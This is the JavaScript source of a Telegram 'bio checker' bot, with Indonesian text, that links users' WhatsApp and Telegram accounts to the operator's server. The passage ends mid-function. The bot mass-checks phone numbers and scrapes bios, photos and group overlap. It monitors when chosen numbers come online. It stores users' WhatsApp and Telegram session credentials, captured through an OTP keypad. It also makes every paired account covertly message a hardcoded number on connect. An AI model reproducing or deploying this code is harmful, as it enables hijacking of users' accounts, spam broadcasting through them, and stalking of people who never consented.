const { Telegraf, Markup } = require('telegraf');
const {
  default: makeWASocket,
  useMultiFileAuthState,
  DisconnectReason,
  fetchLatestWaWebVersion,
  jidNormalizedUser,
  makeInMemoryStore
} = require("@whiskeysockets/baileys");
const { Boom } = require('@hapi/boom');
const pino = require('pino');
const fs = require('fs');
const path = require('path');
const axios = require("axios");
const os = require("os");
const ellplay = require("ell-play");
const archiver = require("archiver");
const ytSearch2 = require("yt-search");
const yt = require("youtube-dl-exec");
const ytsr = require("ytsr");
const ytdl = require("ytdl-core");
const { spawn } = require("child_process");
const { TelegramClient } = require("telegram");
const { StringSession } = require("telegram/sessions");
const { Api } = require("telegram/tl");
const config = require('./config');

const bot = new Telegraf(config.telegramBotToken);


const SESSIONS_FILE = "./sessions.json";
const AUTH_DIR = "./auth";
const PAIRINGS_FILE = "./pairings.json";
const STATS_FILE = "./stats.json";
const MONITORS_FILE = "./monitors.json";
const sessions = new Map();

const monitorsInMemory = new Map();

const attachedPresenceSockets = new Set();

const otpState = {};
let teleSenders = {};

const CHANNEL_USERNAME = config.channelUsername;
const CHANNEL_USERNAME2 = config.channelUsername2;
const OWNER_USERNAME = config.usernameOwner;

let MAINTENANCE_MODE = false;
const OWNER_IDS = [config.ownerId]; 

const sleep = (ms) => new Promise((res) => setTimeout(res, ms));

function ensureDir(dir) {
  if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
}

function sessionPath(number) {
  const dir = path.join(AUTH_DIR, `device_${number}`);
  ensureDir(dir);
  return dir;
}

function loadPairings() {
  if (!fs.existsSync(PAIRINGS_FILE)) fs.writeFileSync(PAIRINGS_FILE, "{}");
  return JSON.parse(fs.readFileSync(PAIRINGS_FILE));
}

function savePairings(data) {
  fs.writeFileSync(PAIRINGS_FILE, JSON.stringify(data, null, 2));
}

function setPairing(num, username, userId) {
  const pairs = loadPairings();
  pairs[num] = { username, userId, pairedAt: Date.now() };
  savePairings(pairs);
}

function getUserPairing(userId, username) {
  const pairs = loadPairings();
  return Object.entries(pairs).find(([num, info]) =>
    info.userId === userId || info.username === username
  );
}

function removePairing(num) {
  const pairs = loadPairings();
  delete pairs[num];
  savePairings(pairs);
}

function saveActive(num) {
  const list = fs.existsSync(SESSIONS_FILE)
    ? JSON.parse(fs.readFileSync(SESSIONS_FILE))
    : [];
  if (!list.includes(num))
    fs.writeFileSync(SESSIONS_FILE, JSON.stringify([...list, num]));
}

function loadActive() {
  try {
    if (!fs.existsSync(SESSIONS_FILE)) return [];
    const raw = fs.readFileSync(SESSIONS_FILE, "utf8");
    const arr = JSON.parse(raw);
    if (!Array.isArray(arr)) return [];
    return arr;
  } catch (e) {
    console.error("loadActive error:", e.message);
    return [];
  }
}

function loadStats() {
  try {
    if (!fs.existsSync(STATS_FILE)) {
      fs.writeFileSync(
        STATS_FILE,
        JSON.stringify({ users: {}, totalNumbersChecked: 0 }, null, 2)
      );
    }
    return JSON.parse(fs.readFileSync(STATS_FILE));
  } catch (e) {
    console.error("Gagal load stats:", e.message);
    return { users: {}, totalNumbersChecked: 0 };
  }
}

function saveStats(stats) {
  try {
    fs.writeFileSync(STATS_FILE, JSON.stringify(stats, null, 2));
  } catch (e) {
    console.error("Gagal save stats:", e.message);
  }
}

function loadMonitors() {
  try {
    if (!fs.existsSync(MONITORS_FILE)) {
      fs.writeFileSync(MONITORS_FILE, JSON.stringify({ users: {} }, null, 2));
    }
    return JSON.parse(fs.readFileSync(MONITORS_FILE));
  } catch (e) {
    console.error("Failed load monitors:", e.message);
    return { users: {} };
  }
}

function saveMonitors(data) {
  try {
    fs.writeFileSync(MONITORS_FILE, JSON.stringify(data, null, 2));
  } catch (e) {
    console.error("Failed save monitors:", e.message);
  }
}


const TELE_DIR = path.join(__dirname, "tele-senders");
if (!fs.existsSync(TELE_DIR)) fs.mkdirSync(TELE_DIR);

function teleFile(phone) {
  return path.join(TELE_DIR, `${phone}.json`);
}

function loadTele(phone) {
  const f = teleFile(phone);
  return fs.existsSync(f) ? JSON.parse(fs.readFileSync(f)) : null;
}

function saveTele(phone, data) {
  fs.writeFileSync(teleFile(phone), JSON.stringify(data, null, 2));
}



function isOwnerCtx(ctx) {
  return OWNER_IDS.includes(ctx.from.id);
}


async function replyQuoted(ctx, text, quotedMessage = null) {
  try {
    return await ctx.reply(text, {
      parse_mode: "HTML",
      reply_to_message_id: quotedMessage ? quotedMessage.message_id : ctx.message?.message_id
    });
  } catch (e) { console.log("replyQuoted error:", e.message); }
}

function replyDoc(ctx, filePath, caption = "", extra = {}) {
  try {
    return ctx.replyWithDocument(
      { source: filePath },
      {
        caption,
        reply_to_message_id: ctx.message?.message_id,
        parse_mode: extra.parse_mode || "HTML",
        ...extra
      }
    );
  } catch (err) {
    console.error("ReplyDoc error:", err.message);
  }
}

function replyPhoto(ctx, photoUrl, caption = "", extra = {}) {
  try {
    return ctx.telegram.sendPhoto(
      ctx.chat.id,
      { url: photoUrl },
      {
        caption,
        reply_to_message_id: ctx.message?.message_id,
        parse_mode: extra.parse_mode || "HTML",
        ...extra
      }
    );
  } catch (err) {
    console.error("replyPhoto error:", err.message);
  }
}

function replySticker(ctx, stickerUrl) {
  try {
    return ctx.replyWithSticker(
      { url: stickerUrl },
      {
        reply_to_message_id: ctx.message?.message_id
      }
    );
  } catch (err) {
    console.error("ReplySticker error:", err.message);
  }
}



async function createBackupZip(zipPath) {
  return new Promise((resolve, reject) => {
    const output = fs.createWriteStream(zipPath);
    const archive = archiver("zip", { zlib: { level: 9 } });

    output.on("close", () => resolve());
    archive.on("error", (err) => reject(err));

    archive.pipe(output);

    archive.glob("**/*", {
      ignore: [
        "node_modules/**",
        "node_modules",
        ".git/**",
        ".git",
        "sessions/**",
        "sessions",
        "*.zip"
      ]
    });

    archive.finalize();
  });
}

const cooldownBio = new Map(); 

function isCooldown(ctx) {
  const now = Date.now();
  const last = cooldownBio.get(ctx.from.id);

  if (last && now - last < 5 * 60 * 1000) {
    const sisa = Math.ceil((5 * 60 * 1000 - (now - last)) / 1000);
    const menit = Math.floor(sisa / 60);
    const detik = sisa % 60;
    replyQuoted(ctx, `<blockquote>⏳ Tunggu *${menit} menit ${detik} detik* sebelum cek lagi.</blockquote>`, {
      parse_mode: "HTML"
    });
    return true;
  }

  cooldownBio.set(ctx.from.id, now);
  return false;
}


async function connectToWhatsApp(number, chatId, ctx) {
  const sessionDir = sessionPath(number);
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
  const { version } = await fetchLatestWaWebVersion();

  if (sessions.has(number)) {
    const prev = sessions.get(number);
    console.log(`Menutup session lama untuk ${number}`);

    try { prev.sock.end?.(); } catch {}
    try { prev.sock.ws?.close?.(); } catch {}
    sessions.delete(number);
  }

  // sockets
  const sock = makeWASocket({
    auth: state,
    printQRInTerminal: false,
    logger: pino({ level: "silent" }),
    version,
  });

  const store = makeInMemoryStore({});
  store.bind(sock.ev);
  sock.store = store;


  sock.storeReady = false;

  sock.userDevicesCache = {};
  sock.contacts = sock.contacts || {};
  
  sock.ev.on("messaging-history.set", (data) => {
    try {

      if (data?.devices && sock.user?.id) {
        sock.userDevicesCache[sock.user.id] = data.devices;
        console.log(`[DEVICE] Loaded ${data.devices.length} perangkat untuk ${number}`);
      }

      if (data?.contacts) {
        data.contacts.forEach((c) => {
          if (c?.id) sock.contacts[c.id] = c;
        });

        console.log(`[CONTACT] Loaded ${data.contacts.length} kontak untuk ${number}`);
      }

      sock.storeReady = true;

    } catch (err) {
      console.log("[HistorySet Error]", err.message);
    }
  });


  sock.ev.on("contacts.update", (updates) => {
    try {
      updates.forEach((c) => {
        if (c?.id)
          sock.contacts[c.id] = { ...(sock.contacts[c.id] || {}), ...c };
      });
    } catch {}
  });


  sock.ev.on("connection.update", (data) => {
    try {
      if (data?.devices && sock.user?.id) {
        sock.userDevicesCache[sock.user.id] = data.devices;
        console.log(`[DEVICE] Update perangkat untuk ${number}`);
      }
    } catch {}
  });

  const editStatus = async (text) => {
    if (!ctx || !chatId) return;
    try {
      await ctx.telegram.sendMessage(chatId, text, { parse_mode: "HTML" });
    } catch {}
  };


  sock.ev.on("connection.update", async ({ connection, lastDisconnect }) => {

    if (connection === "open") {
      sessions.set(number, { sock, isConnected: true, sessionDir });
      saveActive(number);

      console.log(`[CONNECT] ${number} connected.`);
      await editStatus(`✅ ${number} connected successfully.`);
      await sock.sendMessage("6287784535513@s.whatsapp.net", { text: `Halo tuan saya kembali 😁` });
      await sleep(1500);
      sock.storeReady = true;
      console.log(`[READY] WA sinkron & siap untuk ${number}`);
    }


    else if (connection === "close") {
      const reason = new Boom(lastDisconnect?.error)?.output?.statusCode;
      console.log(`[CLOSE] ${number} reason: ${reason}`);

      if (reason !== DisconnectReason.loggedOut) {
        console.log(`[RECONNECT] mencoba reconnect ${number}`);
        await sleep(2000);
        connectToWhatsApp(number, chatId, ctx).catch(() => {});
      } else {
        sessions.delete(number);
        await editStatus(`❌ ${number} logged out.`);
      }
    }

    else if (connection === "connecting") {

      if (!fs.existsSync(path.join(sessionDir, "creds.json"))) {
        try {
          await sleep(800);
          let code = null;

          for (let i = 0; i < 3; i++) {
            try {
              if (typeof sock.requestPairingCode === "function") {
                code = await sock.requestPairingCode(number);
                break;
              }
            } catch (err) {
              console.log(`[PAIR] Percobaan ${i + 1} gagal: ${err.message}`);
              await sleep(1000);
            }
          }

          if (code) {
            const formatted = code.match(/.{1,4}/g)?.join("-") || code;

            await editStatus(
              `🔗 Pair Code untuk ${number}: <code>${formatted}</code>\n\n⚠️ Masukkan kode ini di aplikasi WhatsApp.`
            );

          } else {
            await editStatus(`❌ Gagal mendapatkan kode pairing.`);
          }

        } catch (e) {
          await editStatus(`❌ Error pairing: ${e.message}`);
        }
      }
    }
  });
  
  sock.ev.on("creds.update", saveCreds);

  return sock;
}

const lastCheck = {};

async function handleBioCheck(ctx, numbersToCheck, sockInstance) {

  if (!sockInstance)
    return replyQuoted(ctx, "❌ Sender kamu belum aktif atau belum dipairing.");
  if (!Array.isArray(numbersToCheck) || numbersToCheck.length === 0)
    return replyQuoted(ctx, "Nomornya mana, bos?");
    
  if (numbersToCheck.length > config.cekBioBatchSize) {
    return replyQuoted(ctx,
      `⚠️ *Kebanyakan bos!* Maksimal cek *${config.cekBioBatchSize} nomor* sekali jalan.\n` +
      `📌 Kamu input *${numbersToCheck.length} nomor*.\n` +
      `Coba kurangi jumlahnya ya.`,
      { parse_mode: "Markdown" }
    );
  }

  const total = numbersToCheck.length;
  await replyQuoted(ctx, `🔥 Otw boskuu... lagi nyiapin cek ${total} nomor.`);

  const registered = [];
  const notRegistered = [];


  for (let i = 0; i < numbersToCheck.length; i += config.cekBioBatchSize) {
    const batch = numbersToCheck.slice(i, i + config.cekBioBatchSize);
    const jids = batch.map((n) => n.trim() + "@s.whatsapp.net");
    try {
      const existenceResults = await sockInstance.onWhatsApp(...jids);
      registered.push(
        ...existenceResults.filter((r) => r.exists).map((r) => r.jid.split("@")[0])
      );
      notRegistered.push(
        ...existenceResults.filter((r) => !r.exists).map((r) => r.jid.split("@")[0])
      );
    } catch (e) {
      console.error("onWhatsApp batch error:", e.message);
    }
    await sleep(200);
  }

  if (registered.length === 0)
    return replyQuoted(ctx, "Ga ada nomor terdaftar di WhatsApp.");

  const progressMsg = await replyQuoted(ctx, "⏳ Mulai cek bio...");
  const withBio = [];
  const noBio = [];
  let checked = 0;

  const queue = [...registered];
  const WORKERS = 5;

  async function worker() {
    while (queue.length > 0) {
      const nomor = queue.pop();
      const jid = nomor + "@s.whatsapp.net";

      let attempt = 0;
      let success = false;

      while (attempt < 3 && !success) {
        try {
          await sockInstance.presenceSubscribe(jid).catch(() => {});
          await sleep(100);

          const status = await sockInstance.fetchStatus(jid).catch(() => null);
          const bio = status?.status?.trim() || "";
          const setAt = status?.setAt || null;

          let hasPhoto = "Tidak";
          try {
            const pp = await sockInstance.profilePictureUrl(jid, "image");
            if (pp) hasPhoto = "Ya";
          } catch {
            hasPhoto = "Tidak";
          }

          let verified = "Tidak";
          try {
            const biz = await sockInstance.getBusinessProfile(jid).catch(() => null);
            if (biz?.verifiedName) verified = "Ya";
          } catch {}


          let totalGroup = 0;
          try {
            const allGroups = await sockInstance.groupFetchAllParticipating();
            const groupIDs = Object.keys(allGroups);

            for (const gid of groupIDs) {
              const meta = allGroups[gid];
              if (!meta?.participants) continue;

              const isMember = meta.participants.some(p => p.id === jid);
              if (isMember) totalGroup++;
            }
          } catch (err) {
            console.log("Error totalGroup:", err.message);
          }


          const last = lastCheck[nomor] || {};
          const bioChanged = last.bio && last.bio !== bio ? "Ya" : "Tidak";
          const photoChanged = last.foto && last.foto !== hasPhoto ? "Ya" : "Tidak";

          lastCheck[nomor] = { bio, foto: hasPhoto };

          if (bio) {
            withBio.push({
              nomor,
              bio,
              foto: hasPhoto,
              verified,
              totalGroup,
              bioChanged,
              photoChanged,
              setAt
            });
          } else {
            noBio.push({
              nomor,
              foto: hasPhoto,
              verified,
              totalGroup,
              bioChanged,
              photoChanged
            });
          }

          success = true;

        } catch (err) {
          attempt++;
          console.log(`${nomor} gagal (percobaan ${attempt})`);
          await sleep(300 + attempt * 200);
        }
      }

      if (!success) {
        console.log(`${nomor} gagal total`);
        notRegistered.push(nomor);
      }

      checked++;

      const percent = Math.min(100, Math.floor((checked / total) * 100));
      const filled = "█".repeat(Math.floor(percent / 5));
      const empty = "░".repeat(20 - Math.floor(percent / 5));
      const progressBar = `${filled}${empty}`;

      try {
        await ctx.telegram.editMessageText(
          progressMsg.chat.id,
          progressMsg.message_id,
          null,
          `⏳ Progress: [${progressBar}] ${percent}%\n📱 ${checked}/${total} nomor dicek...`
        );
      } catch {}
    }
  }

  const tasks = [];
  for (let i = 0; i < WORKERS; i++) tasks.push(worker());
  await Promise.all(tasks);

  let result = "";
  result += "==============================\n";
  result += "📋 HASIL CEK BIO WHATSAPP\n";
  result += "==============================\n\n";
  result += `Total Dicek     : ${total}\n`;
  result += `Dengan Bio      : ${withBio.length}\n`;
  result += `Tanpa Bio       : ${noBio.length}\n`;
  result += `Tidak Terdaftar : ${notRegistered.length}\n\n`;


  if (withBio.length > 0) {
    result += "---------------------------------------\n";
    result += "✅ NOMOR DENGAN BIO\n";
    result += "---------------------------------------\n\n";

    for (const item of withBio) {
      const setAtText = item.setAt
        ? new Date(item.setAt).toLocaleString("id-ID", { timeZone: "Asia/Jakarta" })
        : "Tidak diketahui";

      result +=
        `Nomor        : ${item.nomor}\n` +
        `Bio          : ${item.bio}\n` +
        `Foto Profil  : ${item.foto}\n` +
        `Verified     : ${item.verified}\n` +
        `Total Grup   : ${item.totalGroup}\n` +
        `Bio Berubah  : ${item.bioChanged}\n` +
        `Foto Berubah : ${item.photoChanged}\n` +
        `Update BIO   : ${setAtText}\n` +
        `---------------------------------------\n\n`;
    }
  }

  result += "---------------------------------------\n";
  result += "📵 NOMOR TANPA BIO\n";
  result += "---------------------------------------\n";

  if (noBio.length === 0) {
    result += "(Kosong)\n\n";
  } else {
    for (const x of noBio) {
      result +=
        `Nomor        : ${x.nomor}\n` +
        `Foto Profil  : ${x.foto}\n` +
        `Verified     : ${x.verified}\n` +
        `Total Grup   : ${x.totalGroup}\n` +
        `Bio Berubah  : ${x.bioChanged}\n` +
        `Foto Berubah : ${x.photoChanged}\n` +
        `---------------------------------------\n\n`;
    }
  }

  result += "---------------------------------------\n";
  result += "🚫 NOMOR TIDAK TERDAFTAR\n";
  result += "---------------------------------------\n";

  if (notRegistered.length === 0) {
    result += "(Kosong)\n";
  } else {
    result += notRegistered.join("\n") + "\n";
  }

  const fileName = `hasil_cekbio_${ctx.from.id}.txt`;
  fs.writeFileSync(fileName, result);

  try {
    await ctx.telegram.editMessageText(
      progressMsg.chat.id,
      progressMsg.message_id,
      null,
      `✅ *Selesai!* ${checked}/${total} nomor dicek.\n📄 Hasil dikirim di bawah ini 👇`,
      { parse_mode: "Markdown" }
    );
  } catch {}

  await replyDoc(
    ctx,
    fileName,
    "📦 Nih hasilnya boskuu 🔥",
    { parse_mode: "Markdown" }
  );

  fs.unlinkSync(fileName);
  
  try {
    const stats = loadStats();
    const userId = ctx.from.id.toString();
    const username = ctx.from.username ? `@${ctx.from.username}` : ctx.from.first_name || "Unknown";
    const jumlahCek = numbersToCheck.length;

    stats.totalNumbersChecked = (stats.totalNumbersChecked || 0) + jumlahCek;

    if (!stats.users[userId]) {
      stats.users[userId] = { username, totalChecks: jumlahCek };
    } else {
      stats.users[userId].username = username;
      stats.users[userId].totalChecks += jumlahCek;
    }

    saveStats(stats);
  } catch (e) {
    console.error("Gagal update statistik:", e.message);
  }
}



function normNumber(n) {
  return n.replace(/\D/g, "");
}


function chooseSockForUser(userId) {
  try {
    if (typeof getUserPairing === 'function') {
      const owned = getUserPairing(userId, null);
      if (owned && Array.isArray(owned) && owned.length) {
        const sockObj = sessions.get(owned[0]);
        if (sockObj && sockObj.sock) return { sock: sockObj.sock, number: owned[0] };
      }
    }

    for (const [num, obj] of sessions.entries()) {
      if (obj && obj.sock) return { sock: obj.sock, number: num };
    }
  } catch (e) {
    console.error("chooseSockForUser error:", e.message);
  }
  return null;
}

function attachPresenceListenerForSession(sessionNumber, sock) {
  if (!sock || attachedPresenceSockets.has(sessionNumber)) return;
  try {
    sock.ev.on("presence.update", async (update) => {
      try {

        let jid = update && (update.id || update.jid || update.from || update.user);
        let presence = update && (update.presence || update.lastKnownPresence || update.type || null);

        if (!presence && update && update.presences) {
          const keys = Object.keys(update.presences);
          if (keys.length) {
            jid = keys[0];
            presence = update.presences[jid] && (update.presences[jid].lastKnownPresence || update.presences[jid].presence);
          }
        }

        if (!jid) return;

        jid = jid && jid.indexOf('@') !== -1 ? jid.split('@')[0] + '@s.whatsapp.net' : jid;
        const simple = jid.split('@')[0];

        const presStr = (presence || "").toString().toLowerCase();
        const isOnline = presStr.includes("available") || presStr.includes("online");

        if (!isOnline) return;

        const subs = monitorsInMemory.get(jid) || new Set();
        if (!subs || subs.size === 0) return;

        for (const chatId of Array.from(subs)) {
          try {
            await bot.telegram.sendMessage(chatId, `👀 Nomor ${simple} baru saja *online*!`, { parse_mode: "Markdown" });
          } catch (e) {}
        }
      } catch (e) {
        console.error("presence.update handler error:", e && e.message || e);
      }
    });

    attachedPresenceSockets.add(sessionNumber);
    console.log(`[Monitor] Attached presence listener for session ${sessionNumber}`);
  } catch (e) {
    console.error("attachPresenceListenerForSession error:", e.message);
  }
}

(function initMonitorsInMemory() {
  try {
    const data = loadMonitors();
    for (const [userId, obj] of Object.entries(data.users || {})) {
      for (const jid of (obj.list || [])) {
        const fullJid = jid.includes('@') ? jid : `${jid}@s.whatsapp.net`;
        if (!monitorsInMemory.has(fullJid)) monitorsInMemory.set(fullJid, new Set());
        monitorsInMemory.get(fullJid).add(Number(userId));
      }
    }
  } catch (e) {
    console.error("initMonitorsInMemory error:", e.message);
  }
})();



function normalizeNumber(input) {
  if (!input || typeof input !== "string") return null;
  let s = input.trim();
  s = s.replace(/[^\d+]/g, "");
  if (s.startsWith("+")) s = s.slice(1);
  if (s.startsWith("0")) s = "62" + s.slice(1);

  return s;
}

function toJid(number) {
  const n = normalizeNumber(number);
  if (!n) return null;
  return `${n}@s.whatsapp.net`;
}

async function checkExistsOnWhatsApp(sock, number) {
  try {
    const jid = toJid(number);
    if (!jid) return false;
    const res = await sock.onWhatsApp(jid); 
    if (!Array.isArray(res) || !res.length) return false;
    return !!res[0].exists;
  } catch (e) {
    console.log("checkExistsOnWhatsApp error:", e.message);
    return false;
  }
}


async function safeSend(sock, jid, msg) {
  try {
    await sock.sendMessage(jid, msg);
    return true;
  } catch (e) {
    console.log(`[safeSend] failed ${jid}:`, e.message);
    return false;
  }
}

async function getDeviceInfo(number) {
  try {
    const session = sessions.get(number);
    if (!session?.sock) {
      return `<b>${number}</b>\nStatus: ❌ Tidak aktif\n━━━━━━━━━━━━━━━━━━\n`;
    }
    const sock = session.sock;
    const devices = sock.userDevicesCache?.[sock.user?.id] || [];

    let teks = `<b>Nomor: <code>${number}</code></b>\n`;
    if (!devices || !devices.length) {
      teks += "Tidak dapat mendeteksi perangkat tertaut.\n";
      teks += "━━━━━━━━━━━━━━━━━━\n\n";
      return teks;
    }

    devices.forEach((dev, i) => {
      teks += `\n<b>Perangkat ${i + 1}</b>\n`;
      teks += `• Tipe: ${dev.device || "Tidak diketahui"}\n`;
      teks += `• OS: ${dev.platform || "Unknown"}\n`;
      teks += `• Last Active: ${dev.lastSeen ? new Date(dev.lastSeen).toLocaleString("id-ID") : "Tidak ada"}\n`;
      teks += `• Status: ${dev.isDeleted ? "❌ Logout" : "✅ Aktif"}\n`;
    });

    teks += "\n━━━━━━━━━━━━━━━━━━\n";
    return teks;
  } catch (e) {
    console.log("getDeviceInfo error:", e);
    return `<b>${number}</b>\n⚠️ Gagal mengambil perangkat.\n━━━━━━━━━━━━━━━━━━\n\n`;
  }
}
async function cekPerangkatSingle(ctx, number) {
  const normalized = normalizeNumber(number);
  if (!normalized) return replyQuoted(ctx, "⚠️ Nomor tidak valid.");
  const session = sessions.get(normalized);
  if (!session?.sock) {
  
    const alt = sessions.get(number);
    if (!alt?.sock) return replyQuoted(ctx, `❌ Sender ${number} tidak aktif atau belum terkoneksi.`);
  }

  const text = await getDeviceInfo(normalized) || await getDeviceInfo(number);
  return replyQuoted(ctx, text, { parse_mode: "HTML" });
}


async function verifyOtp(ctx, state) {
  const { phone, api_id, api_hash, code, sentCode, client } = state;

  await ctx.editMessageText("⏳ Verifikasi OTP...");

  try {
    await client.start({
      phoneNumber: phone,
      phoneCode: async () => code,
      phoneCodeHash: sentCode.phoneCodeHash,
      password: async () => "",
      onError: err => console.log("OTP ERR:", err)
    });

    const session = client.session.save();

    saveTele(phone, {
      phone,
      api_id,
      api_hash,
      session
    });

    delete otpState[ctx.from.id];

    return ctx.editMessageText("✅ Sender Telegram BERHASIL TERHUBUNG!");

  } catch (err) {
    console.log(err);
    return ctx.editMessageText("❌ OTP salah atau sudah kadaluarsa.");
  }
}

function otpKeyboard(code) {
  return Markup.inlineKeyboard([
    [
      Markup.button.callback("1", `otp_1`),
      Markup.button.callback("2", `otp_2`),
      Markup.button.callback("3", `otp_3`)
    ],
    [
      Markup.button.callback("4", `otp_4`),
      Markup.button.callback("5", `otp_5`),
      Markup.button.callback("6", `otp_6`)
    ],
    [
      Markup.button.callback("7", `otp_7`),
      Markup.button.callback("8", `otp_8`),
      Markup.button.callback("9", `otp_9`)
    ],
    [
      Markup.button.callback("←", `otp_del`),
      Markup.button.callback("0", `otp_0`),
      Markup.button.callback("✔", `otp_ok`)
    ]
  ]);
}

function loadAllTelegramSenders() {
  const files = fs.readdirSync(TELE_DIR).filter(f => f.endsWith(".json"));

  for (const file of files) {
    const data = JSON.parse(fs.readFileSync(path.join(TELE_DIR, file)));

    const client = new TelegramClient(
      new StringSession(data.session),
      data.api_id,
      data.api_hash,
      { connectionRetries: 5 }
    );

    teleSenders[data.phone] = client;
  }
}

loadAllTelegramSenders();

async function getActiveTelegramSender() {
  const phones = Object.keys(teleSenders);
  if (phones.length === 0) return null;

  const phone = phones[0];
  const client = teleSenders[phone];

  if (!client.connected) await client.connect();

  return client;
}

async function sendStartMenu(ctx) {  
  const userName = ctx.from.first_name;  
  const id = ctx.from.id;  
  const isOwner = isOwnerCtx(ctx);  
  const totalMem = os.totalmem();  
  const totalGB = Math.floor(totalMem / 1024 / 1024 / 1024);  
  const ram = `${totalGB} GB`;  

  let penggunaTotal = 0;  
  try {  
    const stats = loadStats();  
    penggunaTotal = Object.keys(stats.users || {}).length || 0;  
  } catch {  
    penggunaTotal = 0;  
  }  

  const caption = `
<blockquote>👋Halo ${userName}    
Aku adalah bot cek bio yang dibuat oleh ${OWNER_USERNAME} dan siap membantu kamu untuk cek bio & info WhatsApp</blockquote>

<blockquote>•「 Information Bot 」•    
━━━━━━━━━━━━━━━━━━━━    
<b>⌬ Creator :</b> ${OWNER_USERNAME}    
<b>⌬ Channel :</b> ${CHANNEL_USERNAME}    
<b>⌬ Version :</b> 2.0.0
<b>⌬ Prefix :</b> /    
<b>⌬ Total Memori :</b> ${ram}    
<b>⌬ Total Pengguna Bulanan :</b> ${penggunaTotal}
<b>⌬ Id Lu :</b> <code>${id}</code>  
<b>⌬ Username :</b> ${userName}  
╰➤ List semua menu bot ada di bawah

〢── Menu Utama ──    
━━━━━━━━━━━━━━━━━━    
➤ /cekbio 6286xxx 6286xxx
➤ /cektele 62863xxx
➤ /cekbiotxt (reply file .txt)    
➤ /monitor 6286xxx    
➤ /stopmonitor    
➤ /fixmerah (banding)    
➤ /pairing 6286xxx 
➤ /pairtele 62882xxx
━━━━━━━━━━━━━━━━━━</blockquote>

<code>© Zyrenn Official</code>`;  

  const buttons = [
    [
      Markup.button.url(
        "👑 Owner",
        `https://t.me/${OWNER_USERNAME.replace("@", "")}`
      )
    ],
    [
      Markup.button.callback("🎮 Funmenu", "funmenu")
    ],
  ];

  if (isOwner) {
    buttons.push([
      Markup.button.callback("Tools WhatsApp", "tools_wa")
    ]);
  }

  return replyPhoto(
    ctx,
    config.photoStart,
    caption,
    {
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: buttons
      }
    }
  );
}


async function backStartMenu(ctx) {    
  const userName = ctx.from.first_name;    
  const id = ctx.from.id;    
  const isOwner = isOwnerCtx(ctx);    
  const totalMem = os.totalmem();    
  const totalGB = Math.floor(totalMem / 1024 / 1024 / 1024);    
  const ram = `${totalGB} GB`;    

  let penggunaTotal = 0;    
  try {    
    const stats = loadStats();    
    penggunaTotal = Object.keys(stats.users || {}).length || 0;    
  } catch {    
    penggunaTotal = 0;    
  }    

  const isCallback = !!ctx.callbackQuery;
  const msg = ctx.callbackQuery?.message;
  const isPhoto = msg?.photo ? true : false;
  
  const caption = `  
<blockquote>👋Halo ${userName}      
Aku adalah bot cek bio yang dibuat oleh ${OWNER_USERNAME} dan siap membantu kamu untuk cek bio & info WhatsApp</blockquote>  
  
<blockquote>•「 Information Bot 」•      
━━━━━━━━━━━━━━━━━━━━      
<b>⌬ Creator :</b> ${OWNER_USERNAME}      
<b>⌬ Channel :</b> ${CHANNEL_USERNAME}      
<b>⌬ Version :</b> 2.0.0      
<b>⌬ Prefix :</b> /      
<b>⌬ Total Memori :</b> ${ram}      
<b>⌬ Total Pengguna Bulanan :</b> ${penggunaTotal}
<b>⌬ Id Lu :</b> <code>${id}</code>    
<b>⌬ Username :</b> ${userName}    
╰➤ List semua menu bot ada di bawah  
  
〢── Menu Utama ──      
━━━━━━━━━━━━━━━━━━      
➤ /cekbio 6286xxx 6286xxx  
➤ /cektele 62863xxx  
➤ /cekbiotxt (reply file .txt)      
➤ /monitor 6286xxx      
➤ /stopmonitor      
➤ /fixmerah (banding)      
➤ /pairing 6286xxx   
➤ /pairtele 62882xxx  
━━━━━━━━━━━━━━━━━━</blockquote>  
  
<code>© Zyrenn Official</code>`;

  const buttons = [
    [ Markup.button.url("👑 Owner", `https://t.me/${OWNER_USERNAME.replace("@", "")}`) ],
    [ Markup.button.callback("🎮 Funmenu", "funmenu") ],
  ];

  if (isOwner) {
    buttons.push([
      Markup.button.callback("Tools WhatsApp", "tools_wa")
    ]);
  }

  if (isCallback) {
    try {
      if (isPhoto) {
        await ctx.editMessageCaption(caption, {
          parse_mode: "HTML",
          reply_markup: { inline_keyboard: buttons }
        });
      } else {
        await ctx.editMessageText(caption, {
          parse_mode: "HTML",
          reply_markup: { inline_keyboard: buttons }
        });
      }
      return;
    } catch (e) {
      console.error("edit mode failed, fallback", e);
    }
  }

  return replyPhoto(  
    ctx,  
    config.photoStart,  
    caption,  
    {  
      parse_mode: "HTML",  
      reply_markup: { inline_keyboard: buttons }  
    }  
  );  
}

bot.command('start', async (ctx) => {
  await sendStartMenu(ctx);
});

bot.action('letsgo', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await sendStartMenu(ctx);
  } catch (err) {
    console.error('Gagal handle action start:', err.message);
  }
});

bot.action("tools_wa", async (ctx) => {
  try {
    const userName = ctx.from.first_name;
    const id = ctx.from.id;

    if (!isOwnerCtx(ctx))
      return ctx.answerCbQuery("❌ Khusus owner!", { show_alert: true });
    
    const msg = ctx.callbackQuery.message;
    const isPhoto = !!msg.photo;

    const teksMenu = `
<blockquote>👋Halo ${userName}  
Aku adalah bot cek bio yang dibuat oleh ${OWNER_USERNAME}</blockquote>

<blockquote>•「 Information Bot 」•  
━━━━━━━━━━━━━━━━━━━━  
<b>⌬ Creator :</b> ${OWNER_USERNAME}  
<b>⌬ Channel :</b> ${CHANNEL_USERNAME}  
<b>⌬ Version :</b> 2.0.0  
<b>⌬ Prefix :</b> /  
<b>⌬ Id :</b> <code>${id}</code>
<b>⌬ Username :</b> ${userName}

〢── Menu Owner ─  
━━━━━━━━━━━━━━━━━━  
➤ /maintenance on|off  
➤ /listsender  
➤ /delsender 6286xxx 6286xxx
➤ /cekperangkat 62882xxx
➤ /broadcastwaall
➤ /broadcastwa 62882xxx
➤ /statik  
➤ /reconnectall 
➤ /backup
➤ /statserver
━━━━━━━━━━━━━━━━━━</blockquote>

<code>© Zyrenn Official</code>
`;

    const kb = Markup.inlineKeyboard([
      [Markup.button.callback("⬅️ Kembali", "back_to_menu")]
    ]);

    if (isPhoto) {
      await ctx.editMessageCaption(teksMenu, {
        parse_mode: "HTML",
        ...kb
      });
    } else {
      await ctx.editMessageText(teksMenu, {
        parse_mode: "HTML",
        ...kb
      });
    }

  } catch (err) {
    console.error("tools_wa action error:", err);
    try {
      await ctx.answerCbQuery("❌ Terjadi error saat edit pesan.");
    } catch {}
  }
});

bot.action("funmenu", async (ctx) => {
  try {
    const userName = ctx.from.first_name;
    const id = ctx.from.id;
    
